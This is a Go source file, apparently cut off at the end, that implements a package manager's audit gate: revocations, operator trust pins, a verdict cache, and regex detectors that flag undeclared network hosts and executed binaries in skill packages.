// Package audit implements the machine-local audit gate (Spec §12): the
// decision semantics, local revocations, operator pins, a blocking canary,
// a small deterministic detector set, and a verdict cache.
//
// Detectors MAY differ between implementations; the decision semantics of
// Spec §12.2 hold whenever audit is enabled.
package audit

import (
	"encoding/json"
	"fmt"
	"net/url"
	"os"
	"path/filepath"
	"reflect"
	"regexp"
	"sort"
	"strings"
	"time"

	"golang.org/x/net/idna"

	"github.com/relux-works/curator-rs/internal/capabilities"
	"github.com/relux-works/curator-rs/internal/config"
	"github.com/relux-works/curator-rs/internal/contextlock"
	"github.com/relux-works/curator-rs/internal/contextpkg"
	"github.com/relux-works/curator-rs/internal/hashing"
	"github.com/relux-works/curator-rs/internal/opaquescan"
	"github.com/relux-works/curator-rs/internal/scriptpolicy"
	"github.com/relux-works/curator-rs/internal/skillspec"
	"github.com/relux-works/curator-rs/internal/whitelist"
)

// Severities and decisions (Spec §12.1, §12.2).
const (
	SeverityInfo     = "info"
	SeverityLow      = "low"
	SeverityMedium   = "medium"
	SeverityHigh     = "high"
	SeverityCritical = "critical"

	DecisionAllow      = "allow"
	DecisionWarn       = "warn"
	DecisionBlock      = "block"
	DecisionRequirePin = "require_pin"
)

var severityRank = map[string]int{
	SeverityInfo: 0, SeverityLow: 1, SeverityMedium: 2, SeverityHigh: 3, SeverityCritical: 4,
}

// PromptVersion and RulesetVersion key the verdict cache together with the
// backend and model (Spec §12.1).
const (
	PromptVersion  = "1"
	RulesetVersion = "8"
)

// findingOpaqueNUL is the shared opaque-NUL finding id: every v1
// pre-hash/pre-trust refusal in the tree carries this same id.
const findingOpaqueNUL = opaquescan.FindingNUL

// Finding is one audit finding.
type Finding struct {
	ID         string `json:"id"`
	Severity   string `json:"severity"`
	File       string `json:"file,omitempty"`
	Evidence   string `json:"evidence"`
	Verifiable bool   `json:"verifiable"`
}

// Subject is one package under audit.
type Subject struct {
	// Kind selects the publication contract: skill, context, or mcp. Empty
	// retains the skill contract for older callers; unknown kinds scan all Markdown.
	Kind          string
	Name          string
	Source        string
	Git           string
	Commit        string
	Snapshot      string
	SchemaVersion int
	// Directory is the normalized selected package directory (core §4.4,
	// draft-sources-v2): "." for a repository root, the portable
	// repository-relative path otherwise. It is part of the audit-cache
	// key, so a verdict for one directory is never reused for another
	// directory merely because repository and commit match. Empty reads
	// as "." for callers that predate the member.
	Directory string
	// Package is the selected source-types schema-1 package identity the
	// audit-cache equality includes in full (core §4.4,
	// skillfile-sources §4): a verdict cached for one repository,
	// commit, or directory is a miss for any other. A zero Package
	// states no identity; only callers without a statable package
	// leave it unset, and their verdicts never match a stated one.
	Package      SourcePackage
	Capabilities capabilities.Manifest
	// HashVersion is the content-hash framing the caller will compute
	// or trust for this subject (Spec §8). The opaque-NUL interim rule
	// applies exactly when it is v1: v2 hashes 0x00 as ordinary data.
	// Zero means v1, like every other carrier reader's missing version.
	HashVersion hashing.Version
	// Commands carries the skill's parsed commands for the script audit
	// warning classes (manager profile §7). A nil map labels nothing,
	// so callers without a parsed manifest keep the previous output.
	Commands map[string]skillspec.Command
}

// subjectVersion resolves the framing in force for one subject. A missing
// version reads as v1 (fail-closed, matching the carrier readers); any
// other unknown version refuses instead of guessing a rule.
func subjectVersion(subject Subject) (hashing.Version, error) {
	switch subject.HashVersion {
	case 0, hashing.VersionV1:
		return hashing.VersionV1, nil
	case hashing.VersionV2:
		return hashing.VersionV2, nil
	default:
		return 0, fmt.Errorf("unsupported content hash version %d", subject.HashVersion)
	}
}

// Report is the audit outcome for one subject.
type Report struct {
	Skill         string
	ContentSHA256 string
	Findings      []Finding
	Decision      string
	Revoked       bool
	Revocation    string
	CacheHit      bool
	// ScriptPolicies is the per-command execution-policy record
	// (manager profile §7): every script command's effective policy
	// identity or its explicit absence, independent of warning
	// eligibility. It is computed fresh from the subject on every
	// path, including cache hits, and persisted with the verdict.
	ScriptPolicies []scriptpolicy.CommandAuditPolicy
}

// ScriptPolicyRecord is one entry of the production audit record: the
// skill, the script command, and its effective execution-policy identity
// or its explicit absence (an empty policy).
type ScriptPolicyRecord struct {
	Skill   string `json:"skill"`
	Command string `json:"command"`
	Policy  string `json:"policy"`
}

// ScriptPolicyRecords reports the per-command execution-policy record for
// every subject in order. Commands without a warning keep their entry:
// warning eligibility never drops a record entry.
func ScriptPolicyRecords(subjects []Subject) []ScriptPolicyRecord {
	var records []ScriptPolicyRecord
	for _, subject := range subjects {
		for _, entry := range scriptpolicy.AuditPoliciesForCommands(subject.Commands) {
			records = append(records, ScriptPolicyRecord{
				Skill: subject.Name, Command: entry.Command, Policy: entry.Policy,
			})
		}
	}
	return records
}

// FormatScriptPolicy renders one audit-record entry for terminal output.
// It is informational, never a warning: absence renders as an explicit
// `(none)` so a reviewer can separate enforced commands from
// declared-only ones on the line itself.
func FormatScriptPolicy(record ScriptPolicyRecord) string {
	policy := record.Policy
	if policy == "" {
		policy = "(none)"
	}
	return fmt.Sprintf("audit info: %s: command '%s' execution_policy=%s",
		record.Skill, record.Command, policy)
}

// Decide implements Spec §12.2 over findings.
func Decide(findings []Finding, mode, failOn string) string {
	if len(findings) == 0 {
		return DecisionAllow
	}
	if mode != "strict" || failOn == "off" {
		return DecisionWarn
	}
	threshold, known := severityRank[failOn]
	if !known {
		threshold = severityRank[SeverityHigh]
	}
	for _, finding := range findings {
		if finding.Verifiable && severityRank[finding.Severity] >= threshold {
			return DecisionBlock
		}
	}
	return DecisionWarn
}

// Gate audits every subject and returns warnings and blocking errors per the
// gate behavior of Spec §12.2. For v1 subjects, opaque NUL files block even
// when optional audit is disabled, because the v1 content hash cannot
// distinguish their tree from a colliding twin. V2 subjects hash NUL bytes
// as ordinary data (Spec §8) and skip the opaque rule entirely.
func Gate(cfg *config.Config, subjects []Subject) (warnings []string, errs []string) {
	return gate(cfg, subjects, true)
}

// GateReadOnly applies the same decisions while leaving the verdict cache and
// trust state unchanged. It is used for dry-run planning.
func GateReadOnly(cfg *config.Config, subjects []Subject) (warnings []string, errs []string) {
	return gate(cfg, subjects, false)
}

func gate(cfg *config.Config, subjects []Subject, persist bool) (warnings []string, errs []string) {
	// NUL-bearing files are opaque under the v1 content framing only
	// (Spec §8 interim rule for v1 readers), so this refusal is
	// independent of the opt-in audit policy. Scan every v1 snapshot
	// before the audit-enabled early return; v2 snapshots hash NUL
	// bytes as ordinary data and skip the scan entirely.
	opaquePaths := make([][]string, len(subjects))
	skipAudit := make([]bool, len(subjects))
	for index, subject := range subjects {
		version, err := subjectVersion(subject)
		if err != nil {
			skipAudit[index] = true
			errs = append(errs, fmt.Sprintf("audit blocked: %s: %v", subject.Name, err))
			continue
		}
		if version != hashing.VersionV1 {
			continue
		}
		paths, err := opaquescan.NULPaths(subject.Snapshot)
		if err != nil {
			skipAudit[index] = true
			errs = append(errs, fmt.Sprintf("audit blocked: %s: opaque snapshot scan: %v", subject.Name, err))
			continue
		}
		opaquePaths[index] = paths
		if len(paths) == 0 {
			continue
		}
		skipAudit[index] = true
		report := opaqueNULReport(paths)
		switch report.Decision {
		case DecisionBlock:
			for _, finding := range report.Findings {
				errs = append(errs, auditFindingMessage("audit blocked", subject.Name, finding))
			}
		case DecisionWarn:
			for _, finding := range report.Findings {
				warnings = append(warnings, auditFindingMessage("audit warning", subject.Name, finding))
			}
		}
	}
	if !cfg.Audit.Enabled {
		return warnings, errs
	}
	if !runStaticCanary() {
		return warnings, append(errs, "audit blocked: audit canary failed: detectors are not producing expected findings")
	}
	for index, subject := range subjects {
		if skipAudit[index] {
			continue
		}
		report, err := auditSubjectWithOpaquePaths(cfg, subject, persist, opaquePaths[index])
		if err != nil {
			errs = append(errs, fmt.Sprintf("audit blocked: %s: %v", subject.Name, err))
			continue
		}
		// Script audit labels are not findings: they are always warnings
		// in every mode, never block, and are never subject to `fail_on`,
		// so they join the warnings on every decision, including allow
		// and block. They are computed fresh per subject, never cached
		// with the verdict findings.
		scriptWarnings := scriptAuditWarnings(subject)
		switch report.Decision {
		case DecisionAllow:
			warnings = append(warnings, scriptWarnings...)
		case DecisionRequirePin:
			errs = append(errs, fmt.Sprintf(
				"audit requires pin: %s: schema v%d has no capabilities; migrate to agent-skill.json schema v3 or pin the content hash %s with a reason",
				subject.Name, subject.SchemaVersion, report.ContentSHA256))
			warnings = append(warnings, scriptWarnings...)
		case DecisionBlock:
			if report.Revoked {
				errs = append(errs, fmt.Sprintf("audit blocked: %s: %s is revoked", subject.Name, report.Revocation))
				warnings = append(warnings, scriptWarnings...)
				continue
			}
			for _, finding := range report.Findings {
				errs = append(errs, auditFindingMessage("audit blocked", subject.Name, finding))
			}
			warnings = append(warnings, scriptWarnings...)
		default: // warn
			for _, finding := range report.Findings {
				warnings = append(warnings, auditFindingMessage("audit warning", subject.Name, finding))
			}
			warnings = append(warnings, scriptWarnings...)
		}
	}
	return warnings, errs
}

// scriptAuditWarnings renders the script warning classes of one subject
// (manager profile §7) as audit warnings. The label text is the closed
// class name, pinned exactly as the conformance vector names it; the
// evidence names the command and the operator action.
func scriptAuditWarnings(subject Subject) []string {
	labelled := scriptpolicy.AuditLabelsForCommands(subject.Commands, subject.Capabilities.Network)
	var warnings []string
	for _, entry := range labelled {
		for _, label := range entry.Labels {
			var evidence string
			switch label {
			case scriptpolicy.LabelDeclaredOnly:
				evidence = fmt.Sprintf("command '%s' is declared-only (no execution_policy); its capabilities bound nothing at run time; adopt execution_policy %q with an interpreter to enforce containment",
					entry.Command, skillspec.ScriptExecutionPolicy)
			case scriptpolicy.LabelUnfilteredDeclaredNetwork:
				evidence = fmt.Sprintf("command '%s' is enforced but its declared network hosts are reporting-only (no portable filtering is applied); declare only the hosts you need",
					entry.Command)
			default:
				evidence = fmt.Sprintf("command '%s' carries %s", entry.Command, label)
			}
			warnings = append(warnings, fmt.Sprintf("audit warning: %s: %s %s - %s",
				subject.Name, SeverityLow, label, evidence))
		}
	}
	return warnings
}

// auditSubject runs the pipeline of Spec §12.1 for one subject.
func auditSubject(cfg *config.Config, subject Subject, persist bool) (Report, error) {
	version, err := subjectVersion(subject)
	if err != nil {
		return Report{}, err
	}
	var opaquePaths []string
	if version == hashing.VersionV1 {
		opaquePaths, err = opaquescan.NULPaths(subject.Snapshot)
		if err != nil {
			return Report{}, fmt.Errorf("opaque snapshot scan: %w", err)
		}
	}
	return auditSubjectWithOpaquePaths(cfg, subject, persist, opaquePaths)
}

func auditSubjectWithOpaquePaths(cfg *config.Config, subject Subject, persist bool, opaquePaths []string) (Report, error) {
	version, err := subjectVersion(subject)
	if err != nil {
		return Report{}, err
	}
	// The version rule is enforced here, not by caller convention: a v2
	// subject never blocks on NUL paths, however they arrived.
	if version != hashing.VersionV1 {
		opaquePaths = nil
	} else if len(opaquePaths) != 0 {
		// Refuse BEFORE hashing: no v1 identity is ever computed over
		// NUL bytes, so the refusal carries no digest. The v1 content
		// hash can collide when file bytes contain NUL, so this result
		// also stays outside the verdict cache: a NUL-free twin must
		// never authorize a NUL-bearing tree with the same hash.
		opaqueReport := opaqueNULReport(opaquePaths)
		return Report{
			Skill:          subject.Name,
			Findings:       opaqueReport.Findings,
			Decision:       opaqueReport.Decision,
			ScriptPolicies: scriptpolicy.AuditPoliciesForCommands(subject.Commands),
		}, nil
	}
	contentHash, err := hashing.ContentSHA256WithVersion(subject.Snapshot, nil, version)
	if err != nil {
		return Report{}, err
	}
	report := Report{
		Skill: subject.Name, ContentSHA256: contentHash,
		ScriptPolicies: scriptpolicy.AuditPoliciesForCommands(subject.Commands),
	}

	// Local revocations block unconditionally (Spec §12.2).
	if reason := revocationReason(cfg, contentHash, subject.Source, subject.Git); reason != "" {
		report.Revoked = true
		report.Revocation = reason
		report.Decision = DecisionBlock
		return report, nil
	}

	// Verdict cache: findings cached by (framing version, content hash),
	// backend, model, versions, and the complete selected package
	// identity (repository, commit, directory) and effective capabilities;
	// the decision is
	// recomputed under the current policy.
	if findings, hit := loadCachedFindings(cfg, contentHash, version, subject); hit {
		report.CacheHit = true
		report.Findings = findings
		report.Decision = decideWithPins(cfg, subject, contentHash, findings)
		if persist {
			backfillScriptPolicies(cfg, contentHash, subject, findings, report.ScriptPolicies)
		}
		return report, nil
	}

	findings := detectWithOpaquePaths(subject.Snapshot, subject.Capabilities, opaquePaths, subject.Kind)
	if persist {
		storeCachedFindings(cfg, contentHash, subject, findings, report.ScriptPolicies)
	}
	report.Findings = findings
	report.Decision = decideWithPins(cfg, subject, contentHash, findings)
	return report, nil
}

func decideWithPins(cfg *config.Config, subject Subject, contentHash string, findings []Finding) string {
	version, err := subjectVersion(subject)
	pinned := err == nil && isPinned(cfg, contentHash, version)
	if cfg.Audit.Mode == "strict" && subject.SchemaVersion < 3 && !pinned {
		return DecisionRequirePin
	}
	// A pin satisfies only the pre-capability requirement; findings still
	// follow the current mode and fail_on threshold on fresh and cached paths.
	return Decide(findings, cfg.Audit.Mode, cfg.Audit.FailOn)
}

// revocationReason matches audit.revocations: content hashes or
// source:<glob> patterns over the source, the git URL, and the identity-ish
// normalized form (Spec §12.2).
func revocationReason(cfg *config.Config, contentHash, source, git string) string {
	return RevocationFor(cfg.Audit.Revocations, contentHash, source, git)
}

// RevocationFor matches a revocation list against a content hash and source
// identities. The profile path (environments §9.1) calls this regardless of
// cfg.Audit.Enabled: revocation always blocks, even when the skill pipeline
// runs advisory. Candidates are the canonical identity, the raw clone URL,
// and (for path packages) the state hash carried as source.
func RevocationFor(revocations []string, contentHash, source, git string) string {
	normalized := hashing.Normalize(contentHash)
	for _, item := range revocations {
		if strings.HasPrefix(item, "source:") {
			pattern := strings.TrimPrefix(item, "source:")
			for _, candidate := range []string{source, git} {
				if candidate == "" {
					continue
				}
				if matched, _ := filepath.Match(pattern, candidate); matched {
					return "source " + pattern
				}
			}
			continue
		}
		if hashing.Normalize(item) == normalized {
			return "content hash " + contentHash
		}
	}
	return ""
}

// CanaryPasses reports whether the static detector canary fires. The profile
// path calls this regardless of cfg.Audit.Enabled: a failing canary always
// blocks profile installation (environments §9.1).
func CanaryPasses() bool { return runStaticCanary() }

// Pin carriers mirror the verdict carriers: schema 1 is the frozen v1
// shape (no hash_version member) and authorizes v1 reads only; schema 2
// carries hash_version for v2 pins. Version and digest form one identity
// (Spec §8), so equal digest text across framings never shares trust.
const (
	pinSchemaV1 = 1
	pinSchemaV2 = 2
)

// Pin records operator trust for a v1 content hash with a reason (Spec
// §12.2). It writes the schema-1 shape, which authorizes v1 reads
// only; v2 identities need PinAtVersion with the v2 framing. Every pin
// records its creation time alongside the content identity, operator
// identity, and reason (manager source-audit contract).
func Pin(home, contentHash, reason, pinnedBy string) (string, error) {
	return PinAtVersion(home, contentHash, hashing.VersionV1, reason, pinnedBy)
}

// PinAtVersion records operator trust for a content hash in the given
// framing version with a reason (Spec §12.2). The version is explicit,
// never inferred from digest bytes: v1 writes the schema-1 shape with
// no hash_version member, v2 writes schema 2 with hash_version 2. Both
// shapes stamp the UTC creation time in the created_at member.
func PinAtVersion(home, contentHash string, version hashing.Version, reason, pinnedBy string) (string, error) {
	// N8: parse the supported content identity before any filesystem
	// access; non-digests never reach the trust directory.
	digest, err := hashing.ParseDigest(contentHash)
	if err != nil {
		return "", err
	}
	record := map[string]any{
		"content_sha256": strings.ToLower(contentHash),
		"pinned":         true,
		"pinned_by":      pinnedBy,
		"reason":         reason,
		"created_at":     time.Now().UTC().Format(time.RFC3339),
	}
	switch version {
	case 0, hashing.VersionV1:
		record["schema_version"] = pinSchemaV1
	case hashing.VersionV2:
		record["schema_version"] = pinSchemaV2
		record["hash_version"] = int(version)
	default:
		return "", fmt.Errorf("unsupported content hash version %d", version)
	}
	dir, err := pinDir(home, digest)
	if err != nil {
		return "", err
	}
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return "", err
	}
	payload, err := json.MarshalIndent(record, "", "  ")
	if err != nil {
		return "", err
	}
	path := filepath.Join(dir, "trust.json")
	return path, os.WriteFile(path, append(payload, '\n'), 0o644)
}

func isPinned(cfg *config.Config, contentHash string, version hashing.Version) bool {
	want := version
	if want == 0 {
		want = hashing.VersionV1
	}
	if want != hashing.VersionV1 && want != hashing.VersionV2 {
		return false
	}
	payload, err := os.ReadFile(filepath.Join(trustDir(cfg.Home(), contentHash), "trust.json")) // #nosec G304
	if err != nil {
		return false
	}
	var data struct {
		Pinned        bool            `json:"pinned"`
		SchemaVersion int             `json:"schema_version"`
		HashVersion   hashing.Version `json:"hash_version"`
	}
	if json.Unmarshal(payload, &data) != nil || !data.Pinned {
		return false
	}
	recordVersion := hashing.VersionV1
	switch data.SchemaVersion {
	case 0, pinSchemaV1:
		// Legacy records without a version are v1.
	case pinSchemaV2:
		recordVersion = data.HashVersion
	default:
		return false
	}
	return recordVersion == want
}

func trustDir(home, contentHash string) string {
	return filepath.Join(home, "audit", hashing.Normalize(contentHash))
}

// pinDir resolves the trust directory for an already-parsed digest and
// refuses any path that escapes the audit namespace. A parsed digest is
// bare hex by construction, so this check is defense in depth: it holds
// even if the digest grammar ever widens.
func pinDir(home, digest string) (string, error) {
	root := filepath.Join(home, "audit")
	dir := filepath.Join(root, digest)
	if dir == root || !strings.HasPrefix(dir, root+string(filepath.Separator)) {
		return "", fmt.Errorf("pin for %q escapes the audit namespace", digest)
	}
	return dir, nil
}

func verdictPath(cfg *config.Config, contentHash string) string {
	key := strings.Join([]string{cfg.Audit.Backend, cfg.Audit.Model, PromptVersion, RulesetVersion}, "-")
	return filepath.Join(trustDir(cfg.Home(), contentHash), "verdict-"+key+".json")
}

// Verdict carriers: schema 1 is the frozen v1 shape (no hash_version
// member); schema 2 carries hash_version for v2 verdicts. A v2 digest is
// never stored in the frozen v1 shape, and a record is honored only when
// its version matches the subject's: version and digest form one
// identity (Spec §8), so equal digest text across framings never shares
// a verdict.
const (
	verdictSchemaV1 = 1
	verdictSchemaV2 = 2
)

// subjectDirectory normalizes the audit-cache directory dimension of one
// subject. Empty predates the member and reads as the repository root.
func subjectDirectory(subject Subject) string {
	if subject.Directory == "" {
		return "."
	}
	return subject.Directory
}

// SkillPackage derives the source-types schema-1 Git package identity one
// audit subject binds: the network-git arm for a canonical network
// identity, the configured-git root arm for a local configured source.
// source defaults to the skill name exactly as in schema 1; directory
// normalizes an unset selection to the repository root. The second result
// is false when no valid arm is statable — a commit that is not a full
// object id, or a subdirectory selection without a network identity —
// and the caller audits without a stated package instead of binding an
// identity the arms forbid.
func SkillPackage(identity, source, name, commit, directory string) (SourcePackage, bool) {
	var format string
	switch len(commit) {
	case 40:
		format = "sha1"
	case 64:
		format = "sha256"
	default:
		return SourcePackage{}, false
	}
	for _, c := range commit {
		if (c < '0' || c > '9') && (c < 'a' || c > 'f') {
			return SourcePackage{}, false
		}
	}
	if directory == "" {
		directory = "."
	}
	if identity != "" {
		return SourcePackage{
			Kind: SourcePackageNetworkGit, Repository: identity,
			Commit: &SourceCommit{ObjectFormat: format, Hex: commit}, Directory: directory,
		}, true
	}
	if directory != "." {
		return SourcePackage{}, false
	}
	if source == "" {
		source = name
	}
	return SourcePackage{
		Kind: SourcePackageConfiguredGit, Source: source,
		Commit: &SourceCommit{ObjectFormat: format, Hex: commit}, Directory: ".",
	}, true
}

// sameAuditPackage reports whether a stored verdict package equals the
// stated subject identity field for field. Either side unstated never
// equals: a verdict cached without an identity cannot satisfy a subject
// that states one, and a stated record cannot satisfy a subject that
// states none.
func sameAuditPackage(record, subject SourcePackage) bool {
	if (record.Kind == "") != (subject.Kind == "") {
		return false
	}
	if record.Kind == "" {
		return true
	}
	if record.Kind != subject.Kind || record.Snapshot != subject.Snapshot ||
		record.Repository != subject.Repository || record.Source != subject.Source ||
		record.Directory != subject.Directory {
		return false
	}
	if (record.Commit == nil) != (subject.Commit == nil) {
		return false
	}
	if record.Commit != nil &&
		(record.Commit.ObjectFormat != subject.Commit.ObjectFormat || record.Commit.Hex != subject.Commit.Hex) {
		return false
	}
	return true
}

func loadCachedFindings(cfg *config.Config, contentHash string, version hashing.Version, subject Subject) ([]Finding, bool) {
	payload, err := os.ReadFile(verdictPath(cfg, contentHash)) // #nosec G304
	if err != nil {
		return nil, false
	}
	var data struct {
		SchemaVersion int                   `json:"schema_version"`
		HashVersion   hashing.Version       `json:"hash_version"`
		Commit        string                `json:"commit"`
		Directory     string                `json:"directory"`
		Package       SourcePackage         `json:"package"`
		Kind          string                `json:"subject_kind"`
		Capabilities  capabilities.Manifest `json:"capabilities"`
		Findings      []Finding             `json:"findings"`
	}
	if err := json.Unmarshal(payload, &data); err != nil {
		return nil, false
	}
	recordVersion := hashing.VersionV1
	switch data.SchemaVersion {
	case 0, verdictSchemaV1:
		// Legacy records without a version are v1.
	case verdictSchemaV2:
		recordVersion = data.HashVersion
	default:
		return nil, false
	}
	if recordVersion != version {
		return nil, false
	}
	// The local audit record binds the complete package identity (core
	// §4.4, skillfile-sources §4 cache equality): a verdict cached for
	// one repository, commit, or directory is a miss for any other, even
	// when the content hash matches. Records that predate the package
	// member state no identity and only ever match a subject that states
	// none; records that predate the directory member bind the root.
	// Publication contracts can differ for the same bytes and capabilities.
	if data.Kind != subject.Kind {
		return nil, false
	}
	if data.Commit != subject.Commit {
		return nil, false
	}
	recordDirectory := data.Directory
	if recordDirectory == "" {
		recordDirectory = "."
	}
	if recordDirectory != subjectDirectory(subject) {
		return nil, false
	}
	if !sameAuditPackage(data.Package, subject.Package) {
		return nil, false
	}
	// Findings depend on the effective declaration, including implicit-none
	// on non-skill paths. Representation differences conservatively miss.
	if !reflect.DeepEqual(data.Capabilities, subject.Capabilities) {
		return nil, false
	}
	return data.Findings, true
}

// backfillScriptPolicies refreshes a cached verdict that predates the
// per-command policy record (manager profile §7). Verdicts written before
// the record existed carry no `script_policies` member; the first writable
// audit rewrites the stored file with the cached findings unchanged and the
// current per-command entries, so the file ends up as a fresh audit would
// have written it. Verdicts that already record policies are left
// untouched, so a subject without parsed commands never clobbers a stored
// record; read-only callers never reach this path and never write.
func backfillScriptPolicies(cfg *config.Config, contentHash string, subject Subject, findings []Finding, policies []scriptpolicy.CommandAuditPolicy) {
	if verdictHasScriptPolicies(cfg, contentHash) {
		return
	}
	storeCachedFindings(cfg, contentHash, subject, findings, policies)
}

// verdictHasScriptPolicies reports whether the stored verdict already
// records the per-command entries. A missing member and an explicit null
// both count as absent: null is the fresh-path encoding of "no script
// commands", so a later subject that carries commands still backfills.
func verdictHasScriptPolicies(cfg *config.Config, contentHash string) bool {
	payload, err := os.ReadFile(verdictPath(cfg, contentHash)) // #nosec G304
	if err != nil {
		return false
	}
	var data struct {
		ScriptPolicies *[]scriptpolicy.CommandAuditPolicy `json:"script_policies"`
	}
	if err := json.Unmarshal(payload, &data); err != nil {
		return false
	}
	return data.ScriptPolicies != nil
}

func storeCachedFindings(cfg *config.Config, contentHash string, subject Subject, findings []Finding, policies []scriptpolicy.CommandAuditPolicy) {
	version, err := subjectVersion(subject)
	if err != nil {
		return
	}
	dir := trustDir(cfg.Home(), contentHash)
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return
	}
	record := map[string]any{
		"schema_version":  verdictSchemaV1,
		"content_sha256":  strings.ToLower(contentHash),
		"skill":           subject.Name,
		"commit":          subject.Commit,
		"directory":       subjectDirectory(subject),
		"backend":         cfg.Audit.Backend,
		"model":           cfg.Audit.Model,
		"prompt_version":  PromptVersion,
		"ruleset_version": RulesetVersion,
		"findings":        findings,
		"capabilities":    subject.Capabilities,
		"subject_kind":    subject.Kind,
		"script_policies": policies,
	}
	// The record binds the stated package identity, when the subject
	// states one, so cache equality covers the complete identity
	// (core §4.4, skillfile-sources §4). Subjects without a statable
	// package omit the member and match only unstated records.
	if subject.Package.Kind != "" {
		record["package"] = subject.Package
	}
	if version == hashing.VersionV2 {
		record["schema_version"] = verdictSchemaV2
		record["hash_version"] = int(version)
	}
	payload, err := json.MarshalIndent(record, "", "  ")
	if err != nil {
		return
	}
	_ = os.WriteFile(verdictPath(cfg, contentHash), append(payload, '\n'), 0o644)
}

// Deterministic detectors: observed behavior vs declared capabilities.
var (
	urlRE  = regexp.MustCompile("https?://[^\\s\"'`<>()\\\\/?#]+")
	execRE = regexp.MustCompile(`(?m)(?:subprocess|exec\.Command|os\.system|shutil\.which)\(\s*["']([A-Za-z0-9._-]+)["']`)
)

func detect(snapshot string, caps capabilities.Manifest) []Finding {
	opaquePaths, err := opaquescan.NULPaths(snapshot)
	if err != nil {
		return []Finding{{
			ID: "audit.opaque.scan-incomplete", Severity: SeverityCritical,
			Evidence:   fmt.Sprintf("cannot establish whether the snapshot contains NUL bytes: %v", err),
			Verifiable: true,
		}}
	}
	return detectWithOpaquePaths(snapshot, caps, opaquePaths, "")
}

func detectWithOpaquePaths(snapshot string, caps capabilities.Manifest, opaquePaths []string, kind string) []Finding {
	if kind == "" {
		kind = contextlock.KindSkill
	}
	findings := opaqueNULFindings(opaquePaths)
	declaredHosts := map[string]bool{}
	for _, host := range caps.Network {
		declaredHosts[strings.ToLower(host)] = true
	}
	declaredExec := map[string]bool{}
	for _, name := range caps.Exec {
		declaredExec[name] = true
	}
	manifestName := "agent-skill.json"
	if _, err := os.Stat(filepath.Join(snapshot, manifestName)); os.IsNotExist(err) {
		manifestName = "csk-skill.json"
	}

	// Only a validated manifest can remove declared runtime/build subtrees.
	// Invalid manifests are rejected by package validation; direct audit callers
	// still get the conservative command-less context without root exclusions.
	includeScripts := true
	var excludeRoots []string
	if spec, err := skillspec.Load(snapshot); err == nil {
		includeScripts = len(spec.Commands) == 0
		excludeRoots = whitelist.ContextExcludedRoots(spec.RuntimeRoots, spec.BuildRoots)
	}

	scanBytes := func(payload []byte, posix string) error {
		text := string(payload)
		for _, rawURL := range urlRE.FindAllString(text, -1) {
			parsed, err := url.Parse(rawURL)
			if err != nil || parsed.Hostname() == "" {
				continue
			}
			host, exempt := classifyNetworkHost(parsed.Hostname())
			if exempt || declaredHost(declaredHosts, host) {
				continue
			}
			findings = append(findings, Finding{
				ID: "audit.capability.network-undeclared", Severity: SeverityHigh,
				File: posix, Evidence: fmt.Sprintf("contacts %s, which no capabilities.network entry covers", host),
				Verifiable: true,
			})
		}
		for _, match := range execRE.FindAllStringSubmatch(text, -1) {
			binary := match[1]
			if declaredExec[binary] {
				continue
			}
			findings = append(findings, Finding{
				ID: "audit.capability.exec-undeclared", Severity: SeverityMedium,
				File: posix, Evidence: fmt.Sprintf("executes %q, which capabilities.exec does not declare", binary),
				Verifiable: true,
			})
		}
		return nil
	}
	scan := func(path, posix string) error {
		payload, err := os.ReadFile(path) // #nosec G304 -- walked snapshot
		if err != nil {
			return nil
		}
		return scanBytes(payload, posix)
	}
	// Context modules are published verbatim, irrespective of extension, class,
	// selector or skill exclusions. Read them through the materializer's reader.
	contextModules := false
	if kind == contextlock.KindContext {
		if manifest, err := contextpkg.LoadManifest(snapshot); err == nil {
			contextModules = true
			for _, module := range manifest.Modules {
				payload, err := contextpkg.ReadModule(snapshot, module)
				posix := contextpkg.ContextDir + "/" + module.Path
				if err != nil {
					findings = append(findings, Finding{ID: "audit.context.scan-incomplete", Severity: SeverityCritical, File: posix, Evidence: "cannot read declared context module", Verifiable: true})
					continue
				}
				_ = scanBytes(payload, posix)
			}
		}
	}
	// Enumerate Markdown through the very same filesystem lookups, walk and
	// predicate as CopyContext. Canonical root aliases on case-insensitive
	// volumes must not escape the audit through directory-entry spelling.
	if kind == contextlock.KindSkill {
		_ = whitelist.WalkContext(snapshot, includeScripts, excludeRoots, func(path, posix string) error {
			if !strings.EqualFold(filepath.Ext(posix), ".md") {
				return nil
			}
			return scan(path, posix) // Agent-facing Markdown.
		})
	}

	// Preserve the historical non-Markdown scripts/manifest scan separately.
	// MCP publishes server configuration, not Markdown. Keep its base all-Markdown
	// scan; unknown kinds and invalid context manifests use that same fallback.
	_ = filepath.WalkDir(snapshot, func(path string, entry os.DirEntry, err error) error {
		if err != nil || entry.IsDir() {
			return nil
		}
		rel, relErr := filepath.Rel(snapshot, path)
		if relErr != nil {
			return nil
		}
		posix := filepath.ToSlash(rel)
		markdown := strings.EqualFold(filepath.Ext(posix), ".md")
		if !strings.HasPrefix(posix, "scripts/") && posix != manifestName && !markdown {
			return nil
		}
		if markdown && (kind == contextlock.KindSkill || contextModules) {
			return nil
		}
		return scan(path, posix)
	})
	sort.Slice(findings, func(i, j int) bool {
		if findings[i].File != findings[j].File {
			return findings[i].File < findings[j].File
		}
		return findings[i].Evidence < findings[j].Evidence
	})
	return findings
}

// classifyNetworkHost implements environments §9.1 and §9.4. An invalid
// IDNA name remains a contact; normalization failure never grants an exemption.
func classifyNetworkHost(raw string) (host string, exempt bool) {
	if raw == "::1" {
		return raw, true
	}
	ascii, err := idna.Lookup.ToASCII(raw)
	if err != nil {
		return strings.ToLower(strings.TrimSuffix(raw, ".")), false
	}
	host = strings.TrimSuffix(strings.ToLower(ascii), ".")
	if host == "localhost" || host == "127.0.0.1" || host == "::1" {
		return host, true
	}
	lastDot := strings.LastIndexByte(host, '.')
	if lastDot <= 0 {
		return host, false
	}
	switch host[lastDot+1:] {
	case "test", "example", "invalid", "localhost":
		return host, true
	}
	return host, false
}

func opaqueNULFindings(paths []string) []Finding {
	findings := make([]Finding, 0, len(paths))
	for _, path := range paths {
		findings = append(findings, Finding{
			ID: findingOpaqueNUL, Severity: SeverityCritical, File: path,
			Evidence:   "regular file contains a NUL byte and is treated as opaque",
			Verifiable: true,
		})
	}
	return findings
}

func opaqueNULReport(paths []string) Report {
	findings := opaqueNULFindings(paths)
	decision := DecisionAllow
	if len(findings) != 0 {
		decision = DecisionBlock
	}
	return Report{Findings: findings, Decision: decision}
}

func auditFindingMessage(prefix, subject string, finding Finding) string {
